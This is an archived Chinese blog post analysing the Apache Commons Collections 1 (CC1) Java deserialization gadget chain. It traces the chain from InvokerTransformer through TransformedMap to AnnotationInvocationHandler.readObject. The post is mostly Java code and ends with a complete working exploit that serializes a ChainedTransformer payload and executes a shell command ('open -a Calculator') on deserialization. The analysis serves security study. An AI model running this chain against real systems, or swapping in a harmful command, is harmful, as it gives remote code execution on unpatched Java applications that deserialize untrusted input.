---
title: Commons Collections 1分析
author: symv1a,symv1a@163.com
blog_name: symv1a
blog_url: https://symya.github.io/
source_url: https://symya.github.io/post/commons-collections-1analysis-25uypm.html
published_at: '2024-11-01'
archived_at: '2027-01-02'
category: 80-dev-ops
tags: []
summary: Commons Collections 1分析环境依赖 1234Apache Commons Collections 3.0 - 4.0后续在 3.2.2/4.1 版本做了修复TransformedMap - jdk < 8u71
  1234567<dependencies> <dependency> <groupId>...
license: 版权归原作者所有
content_hash: sha256:57b9c68cf8cbed6dde2b193ad3223b3e28f0223167ca5dffb087e60a241ee02e
---

> **原文标题**：Commons Collections 1分析
> **作者 / 博客**：symv1a,symv1a@163.com（[symv1a](https://symya.github.io/)）
> **原文链接**：<https://symya.github.io/post/commons-collections-1analysis-25uypm.html>
> **发布日期**：2024-11-01 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

环境依赖

```bash
Apache Commons Collections 3.0 - 4.0
后续在 3.2.2/4.1 版本做了修复

TransformedMap - jdk < 8u71
```

```xml
<dependencies>
    <dependency>
        <groupId>commons-collections</groupId>
        <artifactId>commons-collections</artifactId>
        <version>3.2.1</version>
    </dependency>
</dependencies>
```

# 前置知识

## AbstractMapDecorator

首先 CC 库中提供了一个抽象类 `org.apache.commons.collections.map.AbstractMapDecorator`，这个类是 Map 的扩展，并且从名字中可以知道，这是一个基础的装饰器，用来给 map 提供附加功能，被装饰的 map 存在该类的属性中，并且将所有的操作都转发给这个 map。

这个类有很多实现类，各个类触发的方式不同，重点关注的是 TransformedMap 以及 LazyMap。

---

#### TransformedMap

​`org.apache.commons.collections.map.TransformedMap` 类可以在一个元素被加入到集合内时，自动对该元素进行特定的修饰变换，具体的变换逻辑由 Transformer 来定义，Transformer 在 TransformedMap 实例化时作为参数传入。

也就是说当 TransformedMap 内的 key 或者 value 发生变化时（例如调用 TransformedMap 的 put 方法时），就会触发相应参数的 Transformer 的 transform() 方法。

‍

---

#### LazyMap

​`org.apache.commons.collections.map.LazyMap`​ 与 `TransformedMap`​ 类似，不过差异是调用 `get()`​ 方法时如果传入的 `key`​ 不存在，则会触发相应参数的 `Transformer`​ 的 `transform()` 方法。

与 `LazyMap`​ 具有相同功能的，是 `org.apache.commons.collections.map.DefaultedMap`​，同样是 `get()`​ 方法会触发 `transform` 方法。

---

# 分析链子

## Tranformer 触发点（sink）

CC1链的利用点是`Commons Collections`​库中的`Tranformer`​接口的`transform`方法。

![image](./images/01.webp)

找哪些类实现了 `Transformer` 接口

![image](./images/02.webp)

将所有实现`Transformer`接口的都看一遍，发现了可利用的：

​`InvokerTransformer`​实现了`Transformer`​且实现了`Serializable`

重点看构造器和实现的`transform`方法

```java
    public InvokerTransformer(String methodName, Class[] paramTypes, Object[] args) {
        this.iMethodName = methodName;
        this.iParamTypes = paramTypes;
        this.iArgs = args;
    }

    public Object transform(Object input) {
        if (input == null) {
            return null;
        } else {
            try {
                Class cls = input.getClass();
                Method method = cls.getMethod(this.iMethodName, this.iParamTypes);
                return method.invoke(input, this.iArgs);
            } catch (NoSuchMethodException var4) {
                throw new FunctorException("InvokerTransformer: The method '" + this.iMethodName + "' on '" + input.getClass() + "' does not exist");
            } catch (IllegalAccessException var5) {
                throw new FunctorException("InvokerTransformer: The method '" + this.iMethodName + "' on '" + input.getClass() + "' cannot be accessed");
            } catch (InvocationTargetException ex) {
                throw new FunctorException("InvokerTransformer: The method '" + this.iMethodName + "' on '" + input.getClass() + "' threw an exception", ex);
            }
        }
    }
}
```

其中外部构造器允许传入方法名、参数类型、参数列表

​`transform`接收一个对象，然后反射调用，方法值、参数类型、参数都可控

那么我们就可以利用这里来调用任意类的任意方法，先写一个最经典的，弹计算器的demo

```java
// 正常弹计算器
public class Test {
    public static void main(String[] args) throws Exception {
        Runtime r =  Runtime.getRuntime();
        Class  c = Runtime.class;
        Method m = c.getDeclaredMethod("exec", String.class);
        m.setAccessible(true);
        m.invoke(r,"open -a Calculator");
    }
}
```

![image](./images/03.webp)

尝试用`transform`方法来调用

```java
package org.ysoserial.CC1;

import org.apache.commons.collections.functors.InvokerTransformer;

import java.lang.reflect.Method;

public class Test {
    public static void main(String[] args) throws Exception {
        Runtime r =  Runtime.getRuntime();
        // Class  c = Runtime.class;
        // Method m = c.getDeclaredMethod("exec", String.class);
        //m.setAccessible(true);
        //m.invoke(r,"open -a Calculator");
        InvokerTransformer invokerTransformer = new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"open -a Calculator"});
        invokerTransformer.transform(r);
    }
}
```

![image](./images/04.webp)

确定触发点后，往后找适合的子类，构造漏洞链，直到找到入口点。

---

## TransformedMap

找某个类中的某个方法调用了`transform`​，右键`FindUsages`​，注意勾选上`libraries`，以查找库代码中的调用

![image](./images/05.webp)

记得

![image](./images/06.webp)

其中`TransformedMap.checkSetValue`​调用了`transform`​且`TransformedMap`​类实现了`Serializable`

![image](./images/07.webp)

```java
public class TransformedMap
        extends AbstractInputCheckedMapDecorator
        implements Serializable {

......

    protected TransformedMap(Map map, Transformer keyTransformer, Transformer valueTransformer) {
        super(map);
        this.keyTransformer = keyTransformer;
        this.valueTransformer = valueTransformer;
    }

......

    protected Object checkSetValue(Object value) {
        return valueTransformer.transform(value);
    }
```

可以看到构造器和`checkSetValue`​方法都是protected权限的，也就是说只能本类内部访问，不能外部调用去实例化，那么我们就需要找到内部实例化的工具，这里往上查找，可以找到一个`public`​的静态方法`decorate`

```java
public static Map decorate(Map map, Transformer keyTransformer, Transformer valueTransformer) {
    return new TransformedMap(map, keyTransformer, valueTransformer);
}
```

那么就很明确了，我们可以先调用这个方法，然后实例化这个类，然后再想办法调用`checkSetValue`方法

---

接下来看哪里调用了`checkSetValue`？

![image](https://cdn.jsdelivr.net/gh/symya/MyPic@main/2025/20260106131526.png)

发现`AbstractInputCheckedMapDecorator.setValue`​调用了`checkSetValue`

```java
abstract class AbstractInputCheckedMapDecorator
        extends AbstractMapDecorator {

    /**
     * Constructor only used in deserialization, do not use otherwise.
     */
    protected AbstractInputCheckedMapDecorator() {
        super();
    }

    /**
     * Constructor that wraps (not copies).
     *
     * @param map  the map to decorate, must not be null
     * @throws IllegalArgumentException if map is null
     */
    protected AbstractInputCheckedMapDecorator(Map map) {
        super(map);
    }

......

	static class MapEntry extends AbstractMapEntryDecorator {

        /** The parent map */
        private final AbstractInputCheckedMapDecorator parent;

        protected MapEntry(Map.Entry entry, AbstractInputCheckedMapDecorator parent) {
            super(entry);
            this.parent = parent;
        }

        public Object setValue(Object value) {
            value = parent.checkSetValue(value);
            return entry.setValue(value);
        }
    }
```

Entry代表的是Map中的一个键值对，而我们在Map中我们可以看到有setValue方法，而我们在对Map进行遍历的时候可以调用setValue这个方法

![image](./images/08.webp)

而上面父类`MapEntry`​实际上是重写了`setValue`​方法，它继承了`AbstractMapEntryDecorator`​这个类，这个类中存在`setValue`方法

![image](./images/09.webp)

而这个类又引入了`Map.Entry`​接口，所以我们只需要进行`Map`​遍历，就可以调用`setValue`​方法，然后调用`checkSetValue`

```java
package org.ysoserial.CC1;

import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.map.TransformedMap;

import java.lang.reflect.Method;
import java.util.HashMap;
import java.util.Map;

public class Test {
    public static void main(String[] args) throws Exception {
        Runtime r =  Runtime.getRuntime();
        // Class  c = Runtime.class;
        // Method m = c.getDeclaredMethod("exec", String.class);
        //m.setAccessible(true);
        //m.invoke(r,"open -a Calculator");
        InvokerTransformer invokerTransformer = new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"open -a Calculator"});
        // invokerTransformer.transform(r);
        HashMap<Object, Object> map = new HashMap<>();
        map.put("key", "value");
        Map<Object,Object> transformedMap = TransformedMap.decorate(map,null,invokerTransformer);
        for(Map.Entry<Object,Object> entry:transformedMap.entrySet()){
            entry.setValue(r);
        }
    }
}
```

![image](./images/10.webp)

接着要跟进setValue，谁调用了setValue？

找到`AnnotationInvocationHandler.readObject`

```java
class AnnotationInvocationHandler implements InvocationHandler, Serializable {
    private static final long serialVersionUID = 6182022883658399397L;
    private final Class<? extends Annotation> type;
    private final Map<String, Object> memberValues;

    AnnotationInvocationHandler(Class<? extends Annotation> type, Map<String, Object> memberValues) {
        Class<?>[] superInterfaces = type.getInterfaces();
        if (!type.isAnnotation() ||
            superInterfaces.length != 1 ||
            superInterfaces[0] != java.lang.annotation.Annotation.class)
            throw new AnnotationFormatError("Attempt to create proxy for a non-annotation type.");
        this.type = type;
        this.memberValues = memberValues;
    }

......

private void readObject(java.io.ObjectInputStream s)
        throws java.io.IOException, ClassNotFoundException {
        s.defaultReadObject();

        // Check to make sure that types have not evolved incompatibly

        AnnotationType annotationType = null;
        try {
            annotationType = AnnotationType.getInstance(type);
        } catch(IllegalArgumentException e) {
            // Class is no longer an annotation type; time to punch out
            throw new java.io.InvalidObjectException("Non-annotation type in annotation serial stream");
        }

        Map<String, Class<?>> memberTypes = annotationType.memberTypes();

        // If there are annotation members without values, that
        // situation is handled by the invoke method.
        for (Map.Entry<String, Object> memberValue : memberValues.entrySet()) {
            String name = memberValue.getKey();
            Class<?> memberType = memberTypes.get(name);
            if (memberType != null) {  // i.e. member still exists
                Object value = memberValue.getValue();
                if (!(memberType.isInstance(value) ||
                      value instanceof ExceptionProxy)) {
                    memberValue.setValue(
                        new AnnotationTypeMismatchExceptionProxy(
                            value.getClass() + "[" + value + "]").setMember(
                                annotationType.members().get(name)));
                }
            }
        }
    }
```

可以看到这个类中的`memberValues`是可控的，这样我们就看传入自己需要的，然后实现setValue方法。

但该类没有public声明，只能在本包下被调用。反射，构造poc

```java
package org.ysoserial.CC1;

import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.map.TransformedMap;

import java.io.*;
import java.lang.reflect.Constructor;
import java.lang.reflect.Method;
import java.util.HashMap;
import java.util.Map;

public class Test {
    public static void main(String[] args) throws Exception {
        Runtime r =  Runtime.getRuntime();
        // Class  c = Runtime.class;
        // Method m = c.getDeclaredMethod("exec", String.class);
        //m.setAccessible(true);
        //m.invoke(r,"open -a Calculator");
        InvokerTransformer invokerTransformer = new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"open -a Calculator"});
        // invokerTransformer.transform(r);
        HashMap<Object, Object> map = new HashMap<>();
        map.put("key", "value");
        Map<Object,Object> transformedMap = TransformedMap.decorate(map,null,invokerTransformer);
//        for(Map.Entry<Object,Object> entry:transformedMap.entrySet()){
//            entry.setValue(r);
//        }
        Class c = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor annotationInvocationHandlerConstruction = c.getDeclaredConstructor(Class.class,Map.class);
        annotationInvocationHandlerConstruction.setAccessible(true);
        //找一个合法的注解类型，必须是注解类，否则构造函数会报错
        Object o = annotationInvocationHandlerConstruction.newInstance(Override.class,transformedMap);
        serialize(o);
        unserialize("ser.bin");

    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
        oos.close();
    }

    public static Object unserialize(String filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(filename));
        Object obj = ois.readObject();
        return obj;
    }
}
```

报错。问题出在Runtime不能被序列化以及setValue值不可控上，详情见：[JAVA安全初探(三):CC1链全分析-先知社区](https://xz.aliyun.com/news/12115)

# 完整的CC1链

```java
package org.example.CC3;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import java.io.*;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.Method;
import java.util.HashMap;
import java.util.Map;

public class CC1 {
    public static void main(String[] args) throws Exception{

        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, null}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"open -a Calculator"})
        };

        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        chainedTransformer.transform(Runtime.class);

        HashMap<Object, Object> map = new HashMap<>();
        map.put("value","value");
        Map<Object,Object> transformedMap = TransformedMap.decorate(map,null,chainedTransformer);

        Class c = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor annotationInvocationHandlerConstruction = c.getDeclaredConstructor(Class.class,Map.class);
        annotationInvocationHandlerConstruction.setAccessible(true);
        //Override.class → 随便找一个合法的注解类型（必须是注解类，否则构造函数会报错）
        Object o = annotationInvocationHandlerConstruction.newInstance(Target.class,transformedMap);
        serialize(o);
        unserialize("ser.bin");

    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
        oos.close();
    }

    public static Object unserialize(String filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(filename));
        Object obj = ois.readObject();
        return obj;
    }
}
```

‍
